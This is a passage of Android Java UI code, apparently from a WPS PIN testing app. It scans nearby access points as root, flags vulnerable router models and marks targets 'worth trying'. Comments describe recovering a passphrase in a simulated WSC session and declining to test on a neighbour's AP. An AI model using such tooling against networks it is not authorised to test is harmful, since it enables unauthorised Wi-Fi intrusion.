            wpsScanStatus.setText(text);
            wpsScanStatus.setVisibility(View.VISIBLE);
        } else if (!on) {
            wpsScanStatus.setVisibility(View.GONE);
        }
    }

    private void doWpsScan() {
        if (wpsTaskMgr().isRunning()) {
            Toast.makeText(this, L.s("任务运行中，请先停止", "Task running - stop first"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        wpsTargetMgr.targets().clear();
        wpsTargetMgr.clearSelection();
        wpsTargetMgr.beginScan();          // NEVER/DONE/FAILED → SCANNING
        wpsCapByBssid.clear();             // 重新扫描 → 能力缓存过期，清空
        renderWpsTargets();
        wpsCtrlOk = -1;
        wpsScanBusy(true, L.s("扫描中…", "Scanning…"));
        new Thread(() -> {
            loadVulnList();     // 名单：读盘一次 + 进程内缓存
            java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Target> list =
                    io.github.wlmosv_png.wpaforge.wps.WpsController.scan(this,
                            new io.github.wlmosv_png.wpaforge.wps.WpsController.Listener() {
                                @Override
                                public void onLine(String line) {
                                    if (line == null) return;
                                    if (line.startsWith("CTRL_OK=")) {
                                        wpsCtrlOk = "1".equals(line.substring(8).trim()) ? 1 : 0;
                                        return;
                                    }
                                    if (line.startsWith("AP=")) {
                                        final io.github.wlmosv_png.wpaforge.wps.WpsController.Target t =
                                                io.github.wlmosv_png.wpaforge.wps.WpsController.parseApLine(line);
                                        if (t != null) {
                                            // 设备名读不到就不判：宁可不标，不编
                                            t.vuln = io.github.wlmosv_png.wpaforge.wps.VulnWsc
                                                    .match(t.wpsDevice, vulnEntries);
                                            runOnUiThread(() -> {
                                                wpsTargetMgr.targets().add(t);
                                                renderWpsTargets();
                                            });
                                        }
                                    } else if (line.startsWith("PHASE=")) {
                                        final String p = line.substring(6).trim();
                                        runOnUiThread(() -> {
                                            if (p.startsWith("scan")) {
                                                wpsScanBusy(true, L.s("扫描第 " + p.substring(4).replace('_', '/')
                                                        + " 轮…", "scan round " + p.substring(4)));
                                            } else if ("enum".equals(p)) {
                                                wpsScanBusy(true, L.s("枚举 supplicant BSS 表…",
                                                        "enumerating BSS table…"));
                                            } else if ("caps".equals(p)) {
                                                wpsScanBusy(true, L.s("读取每个 AP 的 WPS 能力…",
                                                        "reading per-AP capabilities…"));
                                            }
                                        });
                                    } else if (line.startsWith("PROGRESS=")) {
                                        final String p = line.substring(9).trim();
                                        runOnUiThread(() -> wpsScanBusy(true,
                                                L.s("读取能力 ", "capabilities ") + p.replace('_', '/')));
                                    } else if (line.startsWith("SCAN_OK=")) {
                                        // 2026-11-08：扫描失败（root 层）如实记录，不让
                                        // 完成回调用「扫描完成：0 个 AP」掩盖真相。
                                        if (!"1".equals(line.substring(8).trim())) {
                                            wpsTargetMgr.setError(L.s("扫描执行失败（supplicant/root 通道异常）",
                                                    "scan failed (supplicant/root channel error)"));
                                        }
                                    } else if (line.startsWith("ERROR=")) {
                                        if (wpsTargetMgr.lastError().isEmpty()) {
                                            wpsTargetMgr.setError(L.s("扫描异常：", "scan error: ")
                                                    + line.substring(6).trim());
                                        }
                                    }
                                }

                                @Override
                                public void onResult(io.github.wlmosv_png.wpaforge.wps.WpsController.Result r) {
                                }

                                @Override
                                public boolean isCancelled() {
                                    return false;
                                }
                            });
            runOnUiThread(() -> {
                wpsScanBusy(false, "");
                // 2026-11-08 扫描修复：终值不再清空流式积累的结果。
                // 老逻辑 clear()+addAll(list) 用 scan() 的终值覆盖流式 onLine 已收集的
                // 目标；若 run() 因超时被中断、终值解析不完整，会把扫描到的列表整表
                // 清空（表现为「扫完 0 个」）。改为增量合并去重：流式已收集的保留，
                // 漏掉的按 BSSID 补进。
                java.util.Map<String, io.github.wlmosv_png.wpaforge.wps.WpsController.Target> merged =
                        new java.util.LinkedHashMap<>();
                for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target t : wpsTargetMgr.targets()) {
                    merged.put(t.bssid, t);
                }
                for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target t : list) {
                    if (!merged.containsKey(t.bssid)) merged.put(t.bssid, t);
                }
                wpsTargetMgr.targets().clear();
                wpsTargetMgr.targets().addAll(merged.values());
                matchAllTargets();
                refreshVulnUi();
                renderWpsTargets();
                // 结论写进扫描状态行（列表现在含普通 AP + 未知能力 AP，措辞不再说
                // 「个支持 WPS 的目标」，改成如实报总数与未知数）
                // 2026-11-09：不再读旧字符串；未知条数由**能力模型**统计
                int unk = 0;
                for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target t : wpsTargetMgr.targets()) {
                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability c =
                            wpsCapabilityOf(t);
                    String v = c == null ? "" : c.verdict;
                    if (v.isEmpty()
                            || io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_UNKNOWN.equals(v)
                            || io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_INCOMPLETE.equals(v)) {
                        unk++;
                    }
                }
                if (wpsScanStatus != null) {
                    // 2026-11-08：扫描失败或空结果时如实说明，不再用「0 个」掩盖根因。
                    if (wpsTargetMgr.targets().isEmpty()) {
                        if (!wpsTargetMgr.lastError().isEmpty()) {
                            wpsScanStatus.setText(wpsTargetMgr.lastError());
                        } else if (Boolean.FALSE.equals(wpsRootOk)) {
                            wpsScanStatus.setText(L.s("root 不可用：扫描无法通过特权通道执行，请检查 root 授权",
                                    "root unavailable: scanning needs the privileged channel, check root"));
                        } else {
                            // helper 没起 / 超时 / stderr 被吞：stdout 空且无 SCAN_OK=0。
                            // 最常见是 su 授权弹窗没点，或 app_process 引导失败。
                            wpsScanStatus.setText(L.s("扫描无返回：可能是 root 授权被拒或通道异常，请授予 root 后重试",
                                    "no scan output: root grant denied or channel error - grant root and retry"));
                        }
                        wpsScanStatus.setTextColor(DANGER);
                    } else {
                        wpsScanStatus.setText(L.s("扫描完成：", "Scan done: ") + wpsTargetMgr.targets().size()
                                + L.s(" 个 AP（", " APs (") + unk
                                + L.s(" 未检测到 WPS 信息）", " with no WPS info detected)"));
                        wpsScanStatus.setTextColor(TEXT);
                    }
                    wpsScanStatus.setVisibility(View.VISIBLE);
                }
                // 状态机收尾：有错误原因 → FAILED（不替换列表）；否则 → DONE（替换列表+计数）
                java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Target> snap =
                        new java.util.ArrayList<>(wpsTargetMgr.targets());
                if (!wpsTargetMgr.lastError().isEmpty()) {
                    wpsTargetMgr.failScan(wpsTargetMgr.lastError());
                } else {
                    wpsTargetMgr.finishScan(snap, snap.size(), snap.size() - unk);
                }
                renderWpsTargets();
                refreshWpsPickedMeta();
                // 2026-11-09 修复（回归）：扫描结束必须显式刷新按钮与断点行 ——
                // 不依赖"自动选中"这条路径，避免按钮停留在禁用态。
                refreshWpsButtons();
                refreshWpsProgress();
            });
        }, "wps-scan").start();
    }

    /** 2026-11-08：刷新顶部目标卡的信号/频段/扫描时间。数据全部来自选中目标与
     * 扫描时间戳；wpsPickedMeta 为空（页未建）时直接跳过。 */
    /**
     * 刷新顶部目标卡（SSID / BSSID / 信号·时间 / 能力标签）。
     *
     * <p>2026-11-09 UI 整改：这是「扫描完成仍显示待检测」的根治点。原实现只刷新一行
     * 元信息，SSID / BSSID / 能力标签都是建页时写死 —— 选了目标也不更新。
     * 现在四行统一由本方法刷新，并被选中目标、扫描完成、清空目标三处调用。
     */
    private void refreshWpsPickedMeta() {
        if (wpsPickedMeta == null) return;
        boolean zh = L.s("a", "b").equals("a");
        if (wpsTargetMgr.selected() == null) {
            if (wpsTargetSsidV != null) {
                wpsTargetSsidV.setText(L.s("（未选择目标）", "(no target)"));
                wpsTargetSsidV.setTextColor(TEXT);
            }
            if (wpsTargetBssidV != null) {
                wpsTargetBssidV.setText(L.s("--:--:--:--:--:--", "--:--:--:--:--:--"));
            }
            wpsPickedMeta.setText(L.s("信号 -- dBm · 最近扫描：--",
                    "rssi -- dBm · last scan: --"));
            setWpsCapTag(WPS_TAG_NONE);
            return;
        }
        if (wpsTargetSsidV != null) {
            wpsTargetSsidV.setText(wpsTargetMgr.selected().ssid == null || wpsTargetMgr.selected().ssid.isEmpty()
                    ? L.s("（隐藏 SSID）", "(hidden SSID)") : wpsTargetMgr.selected().ssid);
            wpsTargetSsidV.setTextColor(TEXT);
        }
        if (wpsTargetBssidV != null) {
            wpsTargetBssidV.setText(wpsTargetMgr.selected().bssid
                    + (wpsTargetMgr.selected().freq > 0 ? "   " + wpsTargetMgr.selected().freq + " MHz" : ""));
        }
        String when = wpsLastScanNote();
        wpsPickedMeta.setText(L.s("信号 ", "rssi ") + wpsTargetMgr.selected().rssi + " dBm"
                + L.s(" · 最近扫描：", " · last scan: ") + when);
        setWpsCapTag(wpsCapStateOf(wpsTargetMgr.selected()));
    }

    // ---- 能力标签状态（区分「能力未知」与「已确认不支持」，不再一律叫「待检测」）----
    private static final int WPS_TAG_NONE = 0;        // 未选择目标
    private static final int WPS_TAG_UNKNOWN = 1;     // 未检测到 WPS 信息 / 能力未知
    private static final int WPS_TAG_OK = 2;          // 声明可接受 PIN
    private static final int WPS_TAG_NO_PIN = 3;      // 声明不收外部 PIN
    private static final int WPS_TAG_LOCKED = 4;      // AP 已锁定

    /**
     * 由目标的能力判定结果映射到标签状态（取真实字段，不臆测）。
     *
     * <p>2026-11-09 架构升级：结论 → 状态 的映射收敛到 {@link WpsUiKit}（可离线单测），
     * 本方法只做「kit 状态 → 本地视觉常量」的适配。
     */
    /**
     * 目标的能力结论（**卡片与标签共用同一来源**）。
     *
     * <p>优先取运行时双通道结果缓存；没有时用扫描期 config_methods 组通道 A 作临时结论。
     * 绝不消费 {@code Target.wpsVerdict} 这类"读不到"字符串。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability
            wpsCapabilityOf(io.github.wlmosv_png.wpaforge.wps.WpsController.Target t) {
        if (t == null) return null;
        io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability c =
                wpsCapByBssid.get(t.bssid);
        if (c != null) return c;
        io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Channel a =
                io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.root(
                        t.bssid, wpsParseConfigMethods(t.wpsMethods),
                        -1, -1, -1, t.wpsDevice, "", System.currentTimeMillis());
        return io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager
                .combine(t.bssid, System.currentTimeMillis(), a, null);
    }

    private int wpsCapStateOf(io.github.wlmosv_png.wpaforge.wps.WpsController.Target t) {
        if (t == null) return WPS_TAG_NONE;
        // 2026-11-09（P0-1）：标签**只认能力管理器的结论**（由 config_methods 实际取值决定）。
        // 修复前直接把 t.wpsVerdict 字符串映射成标签 —— 于是 "NO_WPS"（读不到）
        // 会被当成"明确不支持"，且与运行时双通道结论互相矛盾。
        io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability cap = wpsCapabilityOf(t);
        return cap == null ? WPS_TAG_NONE : wpsUiStateOf(cap.verdict);
    }

    /** 设能力标签（颜色/文案随状态；未知≠不支持，如实区分）。 */
    private void setWpsCapTag(int state) {
        // 2026-11-09：能力结论的**唯一来源**是 WpsCapabilityManager 缓存（wpsCapByBssid），
        // 经 WpsFacade/WpsUiKit 提供给 UI；此处不再维护第二份字符串状态。
        if (wpsCapTag == null) return;
        String txt;
        int fg;
        switch (state) {
            case WPS_TAG_OK:
                txt = L.s("声明可接受 PIN", "declares PIN support");
                fg = AmberTheme.OK;
                break;
            case WPS_TAG_NO_PIN:
                txt = L.s("不收外部 PIN", "no external PIN");
                fg = DANGER;
                break;
            case WPS_TAG_LOCKED:
                txt = L.s("AP 已锁定", "AP locked");
                fg = DANGER;
                break;
            case WPS_TAG_UNKNOWN:
                txt = L.s("能力未知", "capability unknown");
                fg = AmberTheme.TEXT_DIM;
                break;
            default:
                txt = L.s("未选择", "no target");
                fg = AmberTheme.TEXT_DIM;
                break;
        }
        wpsCapTag.setText(txt);
        wpsCapTag.setTextColor(fg);
        wpsCapTag.setBackground(roundBgStroked(
                state == WPS_TAG_OK ? AmberTheme.OK_BG : AmberTheme.NEUTRAL_BG, fg, 14, 0.8f));
    }

    /** 最近一次扫描的相对时间文案；没扫过返回「--」并如实说明。 */
    private String wpsLastScanNote() {
        if (wpsTargetMgr.lastScanAt() <= 0) return "--";
        long sec = (System.currentTimeMillis() - wpsTargetMgr.lastScanAt()) / 1000;
        if (sec < 60) return sec + L.s(" 秒前", "s ago");
        if (sec < 3600) return (sec / 60) + L.s(" 分钟前", "min ago");
        return (sec / 3600) + L.s(" 小时前", "h ago");
    }

    /**
     * 刷新「能力与通道状态」卡 —— 2026-11-10 由「三段长文」压成**三行状态**。
     *
     * <h3>为什么压</h3>
     * 旧版这一段要读十几行，用户的原话是「底下那些状态那么多文字，搞得好像很复杂」。
     * 逐条看冗余在哪：
     *   · 「目标：SSID BSSID」—— 上面那张目标卡已经写了（同一屏重复）；
     *   · 「※「未知」= 没读到 AP 的宣告，不等于目标不支持 PIN」——
     *     这句话本来就写在能力文案里（{@code WpsUiKit.capVerdictText} 产出
     *     「未知（没读到，不等于不支持）」），是同一句说两遍；
     *   · 「※ 能不能验证看下面的实际尝试」—— 第三行自己就在说这件事；
     *   · Root / supplicant / SELinux 三行 —— 都是「本机通道」这**一件事**。
     *
     * <p>现在只留三行「谁 + 现在什么状态」；长解释进长按详情与「?」帮助。
     * <b>判定语义一个都没动</b>：三行的值只来自 WpsFacade / WpsChannelDiag /
     * WpsEngine，WPS 证据规则未被触碰。
     */
    private void renderWpsSummary() {
        if (wpsSummaryCard == null) return;
        final boolean zh = L.s("a", "b").equals("a");
        io.github.wlmosv_png.wpaforge.wps.WpsController.Target tg = wpsTargetMgr.selected();
        io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState fui = wpsFacadeState();

        // ── ① AP 自己的宣告（文案与释义同源，不再另起一段 ※ 解释）
        if (wpsCapValue != null) {
            if (tg == null) {
                wpsCapValue.setText(L.s("未知（未选择目标）", "unknown (no target)"));
                wpsCapValue.setTextColor(AmberTheme.TEXT_DIM);
            } else {
                StringBuilder s = new StringBuilder(fui.capabilityText == null
                        || fui.capabilityText.isEmpty()
                                ? L.s("未知", "unknown") : fui.capabilityText);
                if (fui.capabilityStale) {
                    s.append(L.s(" · 采集已超 5 分钟", " · reading older than 5 min"));
                }
                if (fui.capabilityConflict) {
                    s.append(L.s(" · 两通道结论不一致", " · channels disagree"));
                }
                wpsCapValue.setText(s.toString());
                wpsCapValue.setTextColor(capabilityRowColor(fui));
            }
        }

        // ── ② 本机通道：Root 与 supplicant 并成一行
        //    （2026-11-08 的卡顿修复保持不变：主线程只读缓存，真检测在后台）
        final Boolean rootOk = wpsRootOk;
        if (rootOk == null) ensureWpsRootDiag();
        if (wpsEnvValue != null) {
            String ch = io.github.wlmosv_png.wpaforge.wps.WpsChannelDiag.channelLabel(
                    wpsSelftestDone
                            ? io.github.wlmosv_png.wpaforge.wps.WpsChannelDiag.CHANNEL_OK
                            : io.github.wlmosv_png.wpaforge.wps.WpsChannelDiag.NOT_SELF_TESTED,
                    zh);
            /* 1.9.102：这一行必须加上「协议消息」这一层。
             *
             * 现场事实：本机 logcat 完全没有 WPS 协议日志（实测 0 行），
             * 于是拆半的「前 4 位对不对」判据失效。用户看不到这一条时，
             * 只会觉得「拆半点了没反应 / 白跑」。
             * 三态如实写：可读 / 未观测到 / 未测（跑一次才知道）。 */
            final String evr = io.github.wlmosv_png.wpaforge.wps.WpsController
                    .lastEvReadability();
            final String evText = "READABLE".equals(evr)
                    ? L.s("可读", "readable")
                    : "NOT_OBSERVED".equals(evr)
                        ? L.s("未观测到", "not observed")
                        : L.s("未测", "untested");
            String s = L.s("Root ", "Root ") + (rootOk == null
                    ? L.s("检测中…", "checking…")
                    : (rootOk ? L.s("可用", "OK") : L.s("不可用", "unavailable")))
                    + " · " + ch
                    + L.s(" · 协议消息 ", " · protocol msgs ") + evText;
            wpsEnvValue.setText(s);
            wpsEnvValue.setTextColor(rootOk != null && rootOk
                    ? (wpsSelftestDone ? TEXT : AmberTheme.TEXT_DIM)
                    : AmberTheme.WARN);
        }

        // ── ③ 实际尝试 —— 判断「能不能验证」的唯一依据。
        //    这一行**不再带内部枚举名**（旧版直接显示「状态：IDLE」，
        //    那是 WpsRunState.label() 的日志用字符串，不该出现在界面上）。
        if (wpsTryValue != null) {
            String human;
            int color;
            if (io.github.wlmosv_png.wpaforge.wps.WpsRunState.IDLE
                    == wpsTaskMgr().state().state()) {
                human = L.s("未开始 —— 点「开始」才知道这个目标能不能验证",
                        "not started - press Start to find out");
                color = AmberTheme.TEXT_DIM;
            } else if (wpsTaskMgr().state().isActive()) {
                human = L.s("进行中…", "in progress…");
                color = ACCENT;
            } else if (wpsSession != null) {
                human = io.github.wlmosv_png.wpaforge.wps.WpsEngine
                        .verdictText(wpsSession.verdict, zh);
                color = TEXT;
            } else {
                human = L.s("已结束", "finished");
                color = TEXT;
            }
            wpsTryValue.setText(human);
            wpsTryValue.setTextColor(color);
        }

        /* 「命中验证」——如实标注这条链路到底验证到哪一步。
         *
         * 2026-12-20：本机实跑过一次完整 WSC 会话（Debian 6.12 + mac80211_hwsim
         * 虚拟 802.11 链路；AP=hostapd+WPS 当 registrar，客户端=同版本 wpa_supplicant
         * 当 enrollee），正确 PIN 拿到 M8 与加密凭证、落盘 psk 并完成 WPA2 握手；
         * 错 PIN 被 config_error=18 拒绝。**但没有在外部实体 AP 上打出过命中** ——
         * 本机单射频无法自环（同信道自己的 STA 收不到自己的信标，实测确认），
         * 附近唯一声明可收 PIN 的是他人设备，不在授权范围内。
         * 所以这里既不能写「已验证」，也不能写「未验证」，要写清是哪一种。 */
        if (wpsProofValue != null) {
            wpsProofValue.setText(L.s(
                    "命中链路已跑通（真实 WSC 会话：M8+凭证+口令）· 尚未在外部实体 AP 上验证",
                    "hit path proven on a real WSC session (M8 + credential + passphrase) · "
                            + "not yet on an external physical AP"));
            wpsProofValue.setTextColor(AmberTheme.TEXT_DIM);
        }
    }

    /**
     * 能力行的颜色。
     *
     * <p>只有「已明确」才上色：未知 / 数据不完整一律用弱色 ——
     * 给未知涂警示色会读成「不支持」，这正是 2026-11-09 那次用户误读的根源。
     */
    private int capabilityRowColor(io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState fui) {
        int st = io.github.wlmosv_png.wpaforge.wps.WpsUiKit.capStateOf(fui.capabilityVerdict);
        if (st == io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_OK) return OK_GREEN;
        if (st == io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_NO_PIN
                || st == io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_LOCKED
                || st == io.github.wlmosv_png.wpaforge.wps.WpsUiKit.CAP_CONFLICT) {
            return AmberTheme.WARN;
        }
        return AmberTheme.TEXT_DIM;
    }

    /** 能力卡里的一行：左固定宽标签（弱色）+ 右值（可换行）。返回**值**那个 TextView。 */
    private TextView summaryRow(LinearLayout card, String label, int topGapDp) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        TextView lb = new TextView(this);
        lb.setText(label);
        lb.setTextSize(AmberTheme.FS_BODY);
        lb.setTextColor(AmberTheme.TEXT_FAINT);
        row.addView(lb, new LinearLayout.LayoutParams(px(68),
                ViewGroup.LayoutParams.WRAP_CONTENT));
        TextView v = new TextView(this);
        v.setTextSize(AmberTheme.FS_BODY);
        v.setTextColor(TEXT);
        v.setLineSpacing(px(3), 1f);
        row.addView(v, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        card.addView(row, topGap(topGapDp));
        return v;
    }

    /**
     * 能力详情（长按能力卡）。
     *
     * <p>用户能自己看到：两通道各自读到什么、BSSID 是否匹配、数据是否完整、
     * 采集时间、是否冲突、以及"为什么是这个结论"，而不是只看到一个标签。
     */
    private void showWpsCapabilityDetailDialog() {
        io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState ui = wpsFacadeState();
        StringBuilder sb = new StringBuilder();
        sb.append(ui.capabilityDetail.isEmpty() ? "（尚未检测）" : ui.capabilityDetail);
        sb.append('\n');
        sb.append("【本机通道】\n");
        sb.append("Root：").append(wpsRootOk == null ? "检测中" : (wpsRootOk ? "可用" : "不可用")).append('\n');
        sb.append("supplicant 通道：").append(wpsSelftestDone ? "已真读回包验证" : "未自检").append('\n');
        sb.append("SELinux：").append(wpsRootOk == null ? "（由 helper 执行时确认）"
                : (wpsRootOk ? "策略已就绪" : "不可用")).append('\n');
        sb.append('\n');
        sb.append("【说明】\n");
        sb.append("· 「能力未知」= 没读到 AP 的宣告，不等于目标不支持 PIN\n");
        sb.append("· 「检测到 PIN 支持声明」不等于 PIN 已验证可用\n");
        sb.append("· 能否验证，只看「实际尝试」的结果\n");
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this,
                L.s("WPS 能力详情", "WPS capability detail"), sb.toString());
    }

    /** 2026-11-08：后台线程检测 root 可用性，只在缓存为空时跑一次。 */
    private void ensureWpsRootDiag() {
        if (wpsRootOk != null) return;
        if (wpsRootDiagStarted) return;
        wpsRootDiagStarted = true;
        new Thread(() -> {
            try {
                boolean ok = io.github.wlmosv_png.wpaforge.wps.WpsController.available(this);
                wpsRootOk = ok;
                runOnUiThread(this::renderWpsSummary);
            } catch (Throwable ignored) {
            }
        }, "wps-root-diag").start();
    }

    /** 异步真读一次 supplicant 回包做通道自检（只读，不发 WPS 命令）。 */
    private void wpsRunSelftest() {
        if (wpsSelftestStarted) return;
        wpsSelftestStarted = true;
        new Thread(() -> {
            try {
                io.github.wlmosv_png.wpaforge.wps.WpsController.status(this);
                wpsSelftestDone = true;
                runOnUiThread(this::renderWpsSummary);
            } catch (Throwable ignored) {
            }
        }, "wps-selftest").start();
    }

    private void renderWpsTargets() {
        wpsTargetList.removeAllViews();
        if (wpsTaskMgr().isRunning()) {
            TextView run = new TextView(this);
            run.setText(L.s("任务运行中 —— 先「停止」才能更换目标",
                    "Task running - press Stop to change target"));
            run.setTextSize(AmberTheme.FS_SMALL);
            run.setTextColor(ACCENT);
            run.setPadding(px(4), 0, px(4), px(8));
            wpsTargetList.addView(run);
        }
        if (wpsTargetMgr.targets().isEmpty()) {
            TextView t = new TextView(this);
            // 2026-11-09 架构升级：空态文案由 WpsFacade 依状态机决定，UI 不再自行推断
            //（"扫描完成仍显示待检测"这类错位从此不可能由 UI 拼错导致）。
            io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState uis = wpsFacadeState();
            boolean zhUi = L.s("a", "b").equals("a");
            String hint = zhUi ? uis.emptyHintZh : uis.emptyHintEn;
            t.setText(hint == null || hint.isEmpty()
                    ? L.s("未发现附近网络", "No nearby networks found") : hint);
            t.setTextSize(AmberTheme.FS_BODY);
            t.setTextColor(TEXT_DIM);
            t.setPadding(px(4), px(10), px(4), px(10));
            wpsTargetList.addView(t);
            return;
        }
        final boolean zh = L.s("a", "b").equals("a");
        for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target tg : wpsTargetMgr.targets()) {
            // 每个目标一张**行卡**：名称一行、地址一行、能力/体检一行，右侧信号与状态胶囊。
            // 原来是一个塞了四行居中文字的大按钮（用户反馈"显示的内容很拉胯"）。
            boolean on = wpsTargetMgr.selected() != null && tg.bssid.equals(wpsTargetMgr.selected().bssid);
            // 2026-11-09：列表行也走能力模型（不再从旧 wpsVerdict 推导）
            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability rowCap =
                    wpsCapabilityOf(tg);
            String rowVerdict = rowCap == null
                    ? io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_UNKNOWN
                    : rowCap.verdict;
            boolean worth = !io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_NO_PIN
                    .equals(rowVerdict)
                    && !io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_LOCKED
                    .equals(rowVerdict);

            LinearLayout item = new LinearLayout(this);
            item.setOrientation(LinearLayout.HORIZONTAL);
            item.setBackground(roundBgStroked(on ? AmberTheme.ACCENT_BG : AmberTheme.CARD,
                    on ? ACCENT : AmberTheme.EDGE, AmberTheme.RADIUS_CARD, on ? 1.2f : 0.8f));
            item.setPadding(px(14), px(12), px(12), px(12));
            LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            ilp.bottomMargin = px(8);
            item.setLayoutParams(ilp);
            if (wpsTaskMgr().isRunning()) item.setAlpha(0.6f);

            LinearLayout left = new LinearLayout(this);
            left.setOrientation(LinearLayout.VERTICAL);

            TextView ssid = new TextView(this);
            ssid.setText(tg.ssid);
            ssid.setTextSize(AmberTheme.FS_TITLE);
            ssid.setTextColor(on ? ACCENT : TEXT);
            ssid.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            ssid.setSingleLine(true);
            ssid.setEllipsize(TextUtils.TruncateAt.END);
            left.addView(ssid);

            TextView addr = new TextView(this);
            addr.setText(tg.bssid + "   " + tg.freq + " MHz");
            addr.setTextSize(FS_TINY);
            addr.setTextColor(AmberTheme.TEXT_DIM);
            addr.setTypeface(Typeface.MONOSPACE);
            addr.setSingleLine(true);
            LinearLayout.LayoutParams al2 = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            al2.topMargin = px(4);
            left.addView(addr, al2);

            StringBuilder cap = new StringBuilder();
            cap.append("[").append(io.github.wlmosv_png.wpaforge.wps.WpsUiKit
                    .capVerdictText(rowVerdict, zh)).append("]");
            String rl = tg.reconLabel(zh);
            if (!rl.isEmpty()) {
                cap.append("  ").append(rl);
                if (!tg.reconDetail.isEmpty()) cap.append("  ").append(tg.reconDetail);
            }
            if (!tg.wpsMethods.isEmpty()) cap.append("  ").append(tg.wpsMethods);
            if (!tg.wpsDevice.isEmpty()) cap.append("  · ").append(tg.wpsDevice);
            String vdet = io.github.wlmosv_png.wpaforge.wps.VulnUi.detail(tg.vuln, zh);
            if (!vdet.isEmpty()) cap.append("  ★ ").append(vdet);

            TextView caps = new TextView(this);
            caps.setText(cap.toString());
            caps.setTextSize(FS_TINY);
            caps.setTextColor(worth ? AmberTheme.TEXT_DIM : DANGER);
            caps.setTypeface(Typeface.MONOSPACE);
            caps.setSingleLine(false);
            caps.setMaxLines(3);
            LinearLayout.LayoutParams clp2 = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            clp2.topMargin = px(3);
            left.addView(caps, clp2);

            item.addView(left, new LinearLayout.LayoutParams(0,
                    ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            LinearLayout right = new LinearLayout(this);
            right.setOrientation(LinearLayout.VERTICAL);
            right.setGravity(Gravity.END);
            right.setMinimumWidth(px(70));

            TextView dbm = new TextView(this);
            dbm.setText(tg.rssi + " dBm");
            dbm.setTextSize(AmberTheme.FS_BODY);
            dbm.setTextColor(AmberTheme.signalColor(levelOfRssi(tg.rssi)));
            dbm.setTypeface(Typeface.MONOSPACE);
            dbm.setGravity(Gravity.END);
            dbm.setSingleLine(true);
            right.addView(dbm);

            TextView chip = new TextView(this);
            chip.setText(on ? L.s("已选", "selected")
                    : (worth ? L.s("可试", "worth trying") : L.s("不建议", "not advised")));
            chip.setTextSize(FS_TINY);
            chip.setTextColor(on ? AmberTheme.ON_ACCENT : (worth ? AmberTheme.TEXT_DIM : DANGER));
            chip.setGravity(Gravity.CENTER);
            chip.setBackground(roundBg(on ? ACCENT : (worth ? AmberTheme.CARD_3
                    : AmberTheme.DANGER_SOFT_BG), AmberTheme.RADIUS_CHIP));
            chip.setPadding(px(8), px(3), px(8), px(3));
            LinearLayout.LayoutParams chlp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            chlp.topMargin = px(6);
            right.addView(chip, chlp);

            // 名单命中：单独一枚标记，不改动原来那枚「可试/不建议」的语义
            String vshort = tg.vulnShort(zh);
            if (!vshort.isEmpty()) {
                TextView vchip = new TextView(this);
                vchip.setText(vshort);
                vchip.setTextSize(FS_TINY);
                vchip.setTextColor(AmberTheme.ACCENT_SOFT);
                vchip.setGravity(Gravity.CENTER);
                vchip.setBackground(roundBg(AmberTheme.ACCENT_BG, AmberTheme.RADIUS_CHIP));
                vchip.setPadding(px(8), px(3), px(8), px(3));
                LinearLayout.LayoutParams vclp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                vclp.topMargin = px(6);
                right.addView(vchip, vclp);
            }

            item.addView(right);
            item.setOnClickListener(v -> {
                if (wpsTaskMgr().isRunning()) {
                    Toast.makeText(this, L.s("任务运行中，请先停止再换目标",
                            "Task running - stop first"), Toast.LENGTH_SHORT).show();
                    return;
                }
                wpsTargetMgr.select(tg);
                wpsWarnedBssid = null;      // 换了目标，警告重新计
                closeWpsPicker();           // 从弹窗里选的：选完就收起（列表不属于页面）
                // 选中信息由顶部目标卡（ssidV + wpsPickedMeta）展示，不再用死字段
                refreshWpsPickedMeta();
                refreshWpsButtons();
                renderWpsTargets();
                renderWpsPlanCard();        // 换目标 → 计划与结论必须跟着变
            });
            wpsTargetList.addView(item);
        }
        // 默认选第一个，省一次点击
        if (wpsTargetMgr.selected() == null && !wpsTargetMgr.targets().isEmpty()) {
            wpsTargetMgr.select(wpsTargetMgr.targets().get(0));
            refreshWpsPickedMeta();
